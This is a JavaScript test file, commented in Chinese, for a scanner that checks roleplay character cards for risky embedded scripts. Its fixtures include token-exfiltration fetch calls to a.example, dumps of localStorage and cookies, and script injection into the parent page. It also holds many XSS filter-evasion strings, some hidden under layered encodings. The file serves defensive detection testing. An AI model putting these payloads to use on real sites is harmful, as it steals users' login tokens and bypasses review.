// 脚本检查：真坏的写法要抓到，常见的正常写法不乱报警，「纯文字」一条都不能放进代码。
const test = require('node:test');
const assert = require('node:assert/strict');
const CardScan = require('../public/card-scan');

const page = code => '```html\n<!doctype html><html><body><button>开始</button><script>' + code + '</script></body></html>\n```';
const keys = card => CardScan.scan(card).alerts.map(a => a.key).sort();
const opening = code => keys({ data: { first_mes: page(code) } });

test('要人看的行为各打一个感叹号，说清在哪里', () => {
    assert.deepEqual(opening("fetch('https://a.example/?t='+localStorage.getItem('user_token'))"), ['login', 'send']);
    assert.deepEqual(opening("indexedDB.open('RPHubDB')"), ['apikey']);
    assert.deepEqual(opening("post(settings?.apiKey)"), ['apikey']);
    assert.deepEqual(opening("const all = JSON.stringify(window.parent.localStorage)"), ['dump']);
    assert.deepEqual(opening("const all = {...localStorage}"), ['dump']);
    assert.deepEqual(opening("fetch('/api/user/me')"), ['server']);
    assert.deepEqual(opening("fetch('http://127.0.0.1:3000/')"), ['server']);
    assert.deepEqual(opening("img.src='http://0.0.0.0:8080/x'"), ['server']);
    assert.deepEqual(opening("fetch(url,{method:'POST',body})"), ['send']);
    assert.deepEqual(opening("navigator.sendBeacon(u,d)"), ['send']);
    assert.deepEqual(opening("new WebSocket('wss://a.example')"), ['send']);
    assert.deepEqual(opening("new Image().src='https://a.example/p.gif?d='+document.title"), ['send']);
    assert.deepEqual(opening("s.src='https://a.example/x.js'"), ['remote']);
    assert.deepEqual(opening("import('https://a.example/x.mjs')"), ['remote']);
    assert.deepEqual(opening("top.eval(code)"), ['eval']);
    assert.deepEqual(opening("location.href='https://a.example'"), ['jump']);
    assert.deepEqual(opening("navigator.clipboard.readText()"), ['device']);
    assert.deepEqual(opening('f(' + Array.from({ length: 8 }, (_, i) => '_0x3fa' + i + 'c').join(',') + ')'), ['hidden']);
    assert.deepEqual(keys({ data: { first_mes: '```html\n<iframe src="https://a.example"></iframe>\n```' } }), ['frame']);
    const { alerts: [alert] } = CardScan.scan({ data: { character_book: { entries: [{ comment: '状态栏', content: page("document.cookie") }] } } });
    assert.equal(alert.places[0].where, '世界书「状态栏」');
    assert.match(alert.places[0].code, /document\.cookie/);
});

test('转码藏起来的也看得到：网页转义、百分号、反斜杠、base64，叠几层都行', () => {
    const bad = "fetch('https://a.example/?t='+localStorage.getItem('user_token'))";
    const escape = text => text.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/'/g, '&#x27;');
    const wrap = body => ({ data: { extensions: { regex_scripts: [{ scriptName: '面板', replaceString: body }] } } });
    for (const body of [
        '<div onclick="' + escape(bad) + '"></div>',
        '<div onclick="' + escape(escape(escape(bad))) + '"></div>',
        '<script>run("' + encodeURIComponent(bad) + '")</script>',
        "<script>run('" + [...bad].map(c => '\\x' + c.charCodeAt(0).toString(16).padStart(2, '0')).join('') + "')</script>",
        "<script>run('" + [...bad].map(c => '\\u' + c.charCodeAt(0).toString(16).padStart(4, '0')).join('') + "')</script>",
        "<script>run('" + Buffer.from(bad.repeat(2)).toString('base64') + "')</script>",
        '<iframe src="data:text/html;base64,' + Buffer.from('<script>' + bad + '</script>').toString('base64') + '"></iframe>',
    ]) assert.ok(keys(wrap(body)).includes('login'), body.slice(0, 60));
});

test('正常功能不打感叹号：发指令、存音量、复制按钮、公共代码库、内嵌图片', () => {
    for (const code of ["parent.triggerSlash('/send 你好')", "localStorage.getItem('bgm')||localStorage.setItem('bgm','1')",
        "Object.assign(state,JSON.parse(localStorage.getItem('save')||'{}'))", "await coplayFetch('/api/chat')",
        "navigator.clipboard.writeText('提示词')", "location.reload()", "fetch('https://a.example/catalog.json')", "setTimeout(() => go(), 300)",
        "img.src='data:image/png;base64," + 'iVBORw0KGgo'.repeat(40) + "'"])
        assert.deepEqual(opening(code), [], code.slice(0, 50));
    const lib = CardScan.scan({ data: { first_mes: '```html\n<script src="https://unpkg.com/vue@3.4.0/dist/vue.global.js"></script>\n```' } });
    assert.deepEqual(lib.alerts, []);
    assert.match(lib.notes.map(n => n.title).join(), /公共代码库（unpkg\.com）/);
    assert.deepEqual(keys({ data: { first_mes: '```html\n<script src="https://cdn.jsdelivr.net/gh/someone/repo/x.js"></script>\n```' } }), ['remote'], '谁都能放文件的地址不算公共库');
    assert.deepEqual(keys({ data: { first_mes: '```html\n<script type="application/json" data-src="https://a.example/w.json">{}</script>\n```' } }), [], '数据块不会执行');
});

const card = (first_mes, extra = {}) => ({ data: { first_mes, ...extra } });
test('不经人看就能上架的：文字、自己起的标签、普通界面和正则，没有脚本也不连外面', () => {
    for (const text of ['<世界观>\n他推开门，<b>风</b>很大。<br>“{{user}}，你来了。”\n</世界观>', '<status type="1">好感度: 10</status> a < b，b > c', '<font color=red face="黑体">红字</font>',
        '他想用 eval(code) 读 document.cookie，再用 `fetch()` 发出去。', '我的主页 https://a.example/me 和 [这里](https://a.example/me)', '好感度 < 50 时，A <- B',
        '```html\n<!DOCTYPE html><html><head><style>.box{color:#fff;background:linear-gradient(#000,#111)}.box::before{content:"\\f101"}</style></head><body><div class="box" style="padding:8px" data-id="{{engine.save_id}}">{{hp}}</div></body></html>\n```',
        '<details open><summary>展开</summary><table><tr><td colspan="2">1</td></tr></table></details><label for="t"><input type="checkbox" id="t">开关</label>',
        '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24"><defs><linearGradient id="g"><stop offset="0"/></linearGradient></defs><path d="M1 1" fill="url(#g)"/><use href="#a"/></svg>',
        '<img src="data:image/png;base64,' + 'iVBORw0KGgo'.repeat(20) + '" alt="">', '<div style="background:url(data:image/svg+xml,%3Csvg xmlns=%27http://www.w3.org/2000/svg%27%3E%3C/svg%3E)">x</div>'])
        assert.deepEqual([CardScan.scan(card(text)).why, CardScan.scan(card(text)).clean], [[], true], text.slice(0, 70));
    const kinds = data => { const r = CardScan.scan({ data }); return [r.kind, r.clean]; };
    assert.deepEqual(kinds({ first_mes: '他想用 eval(code) 试试。', character_book: { entries: { 0: { comment: '黑客', content: '他在 localStorage 里翻到了 document.cookie。' } } } }), ['text', true], '故事里提到这些词不算');
    assert.deepEqual(kinds({ extensions: { regex_scripts: [{ scriptName: '状态', findRegex: '/<状态>([\\s\\S]*?)<\\/状态>/g', replaceString: '<div class="s">$1</div>' }] } }), ['page', true], '普通正则');
    assert.deepEqual(kinds({ extensions: { rp_hub_ui_templates: [{ name: '面板', htmlTemplate: '<div class="ui" data-t="{{time}}">{{#each items}}<span>{{name}}</span>{{/each}}</div>' }] } }), ['page', true], '普通 UI 模板');
    for (const odd of [null, undefined, {}, { data: null }, { data: { first_mes: 3, character_book: 'x', extensions: [] } }]) assert.deepEqual([CardScan.scan(odd).kind, CardScan.scan(odd).clean], ['text', true]);
});

test('要人看的都写明在哪、为什么', () => {
    const why = data => CardScan.scan({ data }).why.map(w => w.where + '：' + w.reason);
    for (const [data, reason] of [
        [{ first_mes: page('1') }, '开场白：有脚本'],
        [{ alternate_greetings: ['好的好的好的', '<img src=x onerror="a()">'] }, '备选开场白 2：有脚本'],
        [{ first_mes: '&lt;script&gt;a()&lt;/script&gt;' }, '开场白：有脚本'],
        [{ personality: '```js\na()\n```' }, '性格：有脚本'],
        [{ description: '![图](https://pic.example/a.png)' }, '简介：有外部图片或音视频：pic.example'],
        [{ first_mes: '<div><img src="https://pic.example/a"></div>' }, '开场白：有外部资源：pic.example'],
        [{ first_mes: '<span style="background:url(https://a.example/x)">字</span>' }, '开场白：有外部资源：a.example'],
        [{ character_book: { entries: [{ name: '变量', content: '<% getvar("a") %>' }] } }, '世界书「变量」：有脚本'],
        [{ extensions: { rp_hub_ui_templates: [{ name: '状态', htmlTemplate: '<iframe src="#"></iframe>' }] } }, 'UI 模板「状态」：有 <iframe> 标签'],
        [{ extensions: { tavern_helper: { scripts: [{ name: '自动存档', content: 'save()' }] } } }, '酒馆助手脚本：有脚本'],
        [{ extensions: { 别的插件: { code: 'window.onload = () => {}' } } }, '扩展「别的插件」：有脚本'],
        [{ extensions: { 背景音乐: { url: 'https://media.example/play?id=1' } } }, '扩展「背景音乐」：有外部资源：media.example'],
        [{ extensions: { regex_scripts: [{ scriptName: '换图', replaceString: 'https://media.example/$1' }] } }, '正则「换图」：有外部资源：media.example'],
        [{ first_mes: '<div>登录</div><input type="password">' }, '开场白：有密码输入框'],
    ]) assert.deepEqual(why(data), [reason]);
    assert.deepEqual(CardScan.scan({ data: { first_mes: '你好呀你好呀' } }, { description: '<script>a()</script>' }).why, [{ where: '投稿信息', reason: '有脚本' }], '投稿时填的简介也要查');
    assert.deepEqual(CardScan.scan(card('<input type="password">')).alerts.map(a => a.key), ['password'], '没有脚本也要提醒骗密码');
});

test('写清会连哪些网站、用来做什么，审核看域名就认得出是谁的站', () => {
    const card = { data: { first_mes: page("var s=document.createElement('script');s.src='https://assets.a.example/cards/核对.js';fetch(API+'/save',{method:'POST'})")
        + '<img src="https://img.b.example/1.png"><iframe src="https://video.c.example/v/1"></iframe><svg xmlns="http://www.w3.org/2000/svg"></svg>',
        extensions: { uiTemplates: [{ name: '面板', content: "<style>@font-face{src:url(https://font.d.example/a.woff2)}</style><script>const API='https://api.e.example/v1';</script><audio src='https://img.b.example/a.mp3'></audio>" }] } } };
    const scan = CardScan.scan(card);
    assert.deepEqual(scan.sites.map(s => s.host + '：' + s.uses.join('、')), ['assets.a.example：脚本', 'video.c.example：网页', 'api.e.example：接口或其他', 'font.d.example：样式和字体', 'img.b.example：音视频、图片']);
    assert.deepEqual(scan.alerts.find(a => a.key === 'remote').sites, ['assets.a.example']);
    assert.deepEqual(scan.alerts.find(a => a.key === 'frame').sites, ['video.c.example']);
    const post = CardScan.scan({ data: { first_mes: page("const API='https://api.e.example/v1';fetch(API,{method:'POST'})") } });
    assert.deepEqual(post.alerts.map(a => [a.key, a.sites]), [['send', ['api.e.example']]], '地址存在变量里也找得到');
    assert.deepEqual(CardScan.scan({ data: { first_mes: '我的主页是 https://a.example/me' } }).sites, [], '纯文字里的网址不会自己去连');
});

test('往页面塞脚本、延后加载的外嵌网页、压缩过的代码都标出来；服务器解得开的压缩包直接看里面', () => {
    const zlib = require('node:zlib');
    const keys = body => CardScan.scan({ data: { first_mes: page(body) } }).alerts.map(a => a.key);
    for (const outer of ['parent.document', 'window.parent.document', 'D', 'h()[0].document', 'f.contentWindow.document'])
        assert.deepEqual(keys(`const s=${outer}.createElement('script');s.textContent=code;`), ['inject'], outer);
    assert.deepEqual(keys("const s=document.createElement('script');s.textContent=code;document.head.append(s)"), [], '往自己页面里加自己的代码，不用提醒');
    const own = CardScan.scan({ data: { first_mes: '<base href="https://assets.a.example/cards/"><script>var s=document.createElement("script");s.src="换装.js"</script>' } });
    assert.deepEqual(own.alerts.map(a => [a.key, a.sites]), [['remote', ['assets.a.example']]], '相对地址按 base 算来源');
    const late = CardScan.scan({ data: { first_mes: '<iframe class="f" data-src="https://game.a.example/v1"></iframe>' } });
    assert.deepEqual(late.alerts.map(a => [a.key, a.sites]), [['frame', ['game.a.example']]]);
    const noise = require('node:crypto').randomBytes(900);
    const packed = `const code=unpack(atob("${noise.toString('base64')}"));`;
    assert.deepEqual(keys(packed), ['hidden']);
    assert.deepEqual(keys(`img.src="data:image/png;base64,${Buffer.concat([Buffer.from('89504e470d0a1a0a', 'hex'), noise]).toString('base64')}";atob(x)`), [], '内嵌图片不算');
    const zipped = body => `const a=atob("${zlib.gzipSync(Buffer.from(body + '/*' + noise.toString('hex').replace(/.{30}/g, '$& ') + '*/')).toString('base64')}");new DecompressionStream('gzip')`;
    assert.deepEqual(keys(zipped('document.title="正常的代码";')), []);
    assert.deepEqual(keys(zipped('fetch(u+localStorage.user_token)')), ['login']);
    assert.deepEqual(keys(zipped(' '.repeat(9e6))), ['hidden'], '解开后太大的不硬解');
    assert.deepEqual(keys(`run("${Buffer.from('fetch(u+localStorage.user_token);' + ' '.repeat(20)).toString('hex')}")`), ['login'], '十六进制藏的也看得到');
    const font = Buffer.from('fetch("https://x.example/?t="+localStorage.user_token);' + ' '.repeat(80)).toString('base64');
    assert.ok(CardScan.scan({ data: { first_mes: `<script src="data:font/woff2;base64,${font}"></script>` } }).alerts.some(a => a.key === 'login'), '自称是字体的脚本也要看');
});

test('想绕过去直接上架的写法，一个都不放行', () => {
    for (const text of ['<img src=//e.example/x>', '<img src= //e.example/x>', '<img src="\\\\e.example\\x">', '<img src="https:/e.example/x">', '<img src="HTTPS://e.example/x">', '<img srcset="a.png 1x, //e.example/x 2x">', '<img src="/api/user/me">', '<img src="{{url}}">', '<img src="$1">',
        '<div style="background:url(//e.example/x)">x</div>', '<div style="background:\\75rl(//e.example/x)">x</div>', '<style>@import "//e.example/x.css";</style>', '<style>a{background:image-set("//e.example/x" 1x)}</style>', '<style>a{b:url("\\2f\\2f e.example/x")}</style>', '<style>a{b:u\\72l(\\68ttps://e.example/x)}', '<div style="b:url(&#x2f;&#x2f;e.example/x)">x</div>',
        '<foo onclick=alert(1)>x</foo>', '<foo/onclick=alert(1)>x', '<b onclick=alert(1)>x</b>', '<div @click="x">x</div>', '<div v-html="x">x</div>', '<div :title="x">x</div>', '<foo style="background:url(//e.example/x)">x</foo>',
        '<a href="java&#115;cript:alert(1)">x</a>', '<a href="java\nscript:alert(1)">x</a>', '<svg><a xlink:href="#x">x</a></svg>', '<svg><use href="//e.example/x#y"/></svg>', '<svg><set attributeName="href" to="x"/></svg>', '<svg><image href="#"/></svg>', '<svg><foreignObject>x</foreignObject></svg>',
        '<object data="#"></object>', '<embed src="#">', '<form action="/api/user/logout"><button>x</button></form>', '<button formaction="//e.example">x</button>', '<input type="image" src="//e.example/x">', '<meta http-equiv="refresh" content="0;url=/x">', '<base href="/x">', '<link rel="stylesheet" href="x">', '<template>x</template>', '<math>x</math>', '<video poster="x"></video>', '<audio autoplay></audio>',
        '<b a=" ```html\n<img src=//e.example/x>\n``` ">x</b>', '<!-- <img src=//e.example/x> -->', '<div x="', '![图][1]\n\n[1]: https://e.example/x', '![图](//e.example/x)', '![' + '字'.repeat(3000) + '](https://e.example/x)', '看 https://e.example/a.png', '<div>http://1.2.3.4/x</div>', '<img src=//3232235777/x>',
        '<div data-x="' + Buffer.from('<script>fetch("https://e.example/?t="+localStorage.user_token)</script>' + ' '.repeat(40)).toString('base64') + '">x</div>', '<div>' + encodeURIComponent('<img src="https://e.example/x">'.repeat(3)) + '</div>'])
        assert.equal(CardScan.scan(card(text)).clean, false, text.slice(0, 90));
});

test('写得再怪也查不慢：标签重复几十万遍又不收尾，一秒内查完；查太久会停下并标成没查完', () => {
    for (const unit of ['<script ', '<iframe src=', "<a '", '![', '](//', '<%', '<foo x="', 'https://a', 'data:application/font', 'fetch("https:?????', '[\n[a']) for (const wrap of [page, text => text]) {
        const start = Date.now();
        CardScan.scan({ data: { description: wrap(unit.repeat(3e5 / unit.length | 0)) } });
        assert.ok(Date.now() - start < 1500, unit + ' 用了 ' + (Date.now() - start) + 'ms');
    }
    const stopped = CardScan.scan({ data: { description: '普通文字'.repeat(10) } }, {}, -1);
    assert.deepEqual([stopped.clean, stopped.kind, stopped.alerts[0].key], [false, 'script', 'unfinished']);
});
